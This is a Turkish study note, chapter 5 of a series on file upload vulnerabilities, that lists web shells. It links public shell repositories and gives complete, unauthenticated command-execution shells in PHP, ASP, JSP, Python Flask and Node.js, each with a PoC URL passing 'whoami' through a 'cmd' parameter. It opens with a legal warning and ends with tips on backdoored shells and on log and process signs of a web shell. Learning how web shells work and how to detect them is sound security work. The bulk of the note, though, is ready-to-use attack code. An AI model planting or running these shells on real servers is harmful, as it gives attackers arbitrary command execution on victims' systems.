---
title: "Bölüm 5 - Web Shell Listesi"
ana-not: "[[00_Unrestricted_File_Upload_İndeks]]"
tarih: 2026-12-26
aliases:
  - Web Shell Listesi
  - P0wny Shell
tags:
  - siber-guvenlik
  - web
  - file-upload
  - web-shell
---

# Bölüm 5 - Web Shell Listesi

> 📚 [İndeks](00_Unrestricted_File_Upload_%C4%B0ndeks.md) · ⬅️ [Bölüm 4](04_Filtre_Atlatma_Teknikleri.md)

> [!WARNING]
> **Yasal uyarı**
> Web shell'leri yalnızca kendi lab ortamında veya izinli hedeflerde kullan.

Dosya yükleme zafiyetlerinde daha rahat bir şekilde komut çalıştırılabilmek için daha kapsamlı özellikler sunan web shell'ler kullanılabilir. Bunlar GitHub üzerinden bulunabilmektedir.

`github.com/tennc/webshell` adresinde bulunan web shell reposu içerisinde tüm programlama dilleri için web shell dosyaları paylaşılmaktadır. İhtiyaca göre buradan shell seçilebilir.

## P0wny Shell
P0wny Shell, PHP dili için geliştirilmiş bir web shell olup basit bir kullanıma sahip olması nedeniyle popüler olarak kullanılmaktadır. `github.com/flozz/p0wny-shell` adresinden kolay bir şekilde indirilerek kullanılması mümkündür.

## Basit Shell Kodları

### PHP
PHP için basit bir web shell, sunucuda komut çalıştırmak için kullanılabilir:

```php
<?php
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
```

**PoC (Proof of Concept)**

```
http://example.com/shell.php?cmd=whoami
```

Bu URL, sunucuda `whoami` komutunu çalıştıracak ve çıktısını döndürecektir.

### ASP
ASP için basit bir web shell, sunucuda komut çalıştırmak için kullanılabilir:

```asp
<% 
If Request.QueryString("cmd") <> "" Then 
    Set objShell = Server.CreateObject("WScript.Shell") 
    Set objExec = objShell.Exec(Request.QueryString("cmd")) 
    Set objOutput = objExec.StdOut 
    Response.Write("<pre>" & objOutput.ReadAll() & "</pre>") 
End If 
%>
```

**PoC (Proof of Concept)**

```
http://example.com/shell.asp?cmd=whoami
```

Bu URL, sunucuda `whoami` komutunu çalıştıracak ve çıktısını döndürecektir.

### JSP
JSP için basit bir web shell, sunucuda komut çalıştırmak için kullanılabilir:

```jsp
<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    String s = "";
    Process p = Runtime.getRuntime().exec(cmd);
    BufferedReader sI = new BufferedReader(new InputStreamReader(p.getInputStream()));
    while ((s = sI.readLine()) != null) {
        out.println(s);
    }
}
%>
```

**PoC (Proof of Concept)**

```
http://example.com/shell.jsp?cmd=whoami
```

Bu URL, sunucuda `whoami` komutunu çalıştıracak ve çıktısını döndürecektir.

### Python
Python için basit bir web shell, sunucuda komut çalıştırmak için kullanılabilir:

```python
import os
from flask import Flask, request

app = Flask(__name__)

@app.route('/shell', methods=['GET'])
def shell():
    cmd = request.args.get('cmd')
    if cmd:
        output = os.popen(cmd).read()
        return f"<pre>{output}</pre>"
    return "<pre>No command provided</pre>"

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
```

**PoC (Proof of Concept)**

```
http://example.com:8080/shell?cmd=whoami
```

Bu örnek yüklenip çağrılan bir dosya değil, sunucuda ayrı bir uygulama olarak çalıştırılması gereken bir web shell'dir; bu nedenle adres 8080 portundaki `/shell` yoludur.

Bu URL, sunucuda `whoami` komutunu çalıştıracak ve çıktısını döndürecektir.

### Node.js
Node.js için basit bir web shell, sunucuda komut çalıştırmak için kullanılabilir:

```javascript
const express = require('express');
const { exec } = require('child_process');

const app = express();

app.get('/shell', (req, res) => {
  const cmd = req.query.cmd;
  if (cmd) {
    exec(cmd, (error, stdout, stderr) => {
      if (error) {
        res.send(`<pre>${stderr}</pre>`);
        return;
      }
      res.send(`<pre>${stdout}</pre>`);
    });
  } else {
    res.send('<pre>No command provided</pre>');
  }
});

app.listen(8080, '0.0.0.0', () => {
  console.log('Web shell running on port 8080');
});
```

**PoC (Proof of Concept)**

```
http://example.com:8080/shell?cmd=whoami
```

Bu örnek yüklenip çağrılan bir dosya değil, sunucuda ayrı bir uygulama olarak çalıştırılması gereken bir web shell'dir; bu nedenle adres 8080 portundaki `/shell` yoludur.

Bu URL, sunucuda `whoami` komutunu çalıştıracak ve çıktısını döndürecektir.

> [!TIP]
> **Ek not (kaynak metne ait değil)**
> - **Hazır shell'lere dikkat:** İnternette paylaşılan web shell'lerin içinde, shell'i kullananı hedef alan arka kapılar bulunabilir. Kullanmadan önce kodunu oku ve yalnızca izole bir lab makinesinde çalıştır.
> - **Kimlik doğrulama yok:** Bu örneklerde parola kontrolü yoktur, adresi bilen herkes komut çalıştırabilir. Lab bitince dosyayı sunucudan sil.
> - **Savunma tarafı:** Yükleme dizininde beklenmeyen `.php`, `.asp` veya `.jsp` dosyaları, erişim loglarında `?cmd=` gibi parametreler ve web sunucusu kullanıcısının (`www-data`, `apache`) `sh` veya `cmd.exe` başlatması web shell belirtisidir.

---
> 📚 [İndeks](00_Unrestricted_File_Upload_%C4%B0ndeks.md) · ⬅️ [Bölüm 4](04_Filtre_Atlatma_Teknikleri.md)
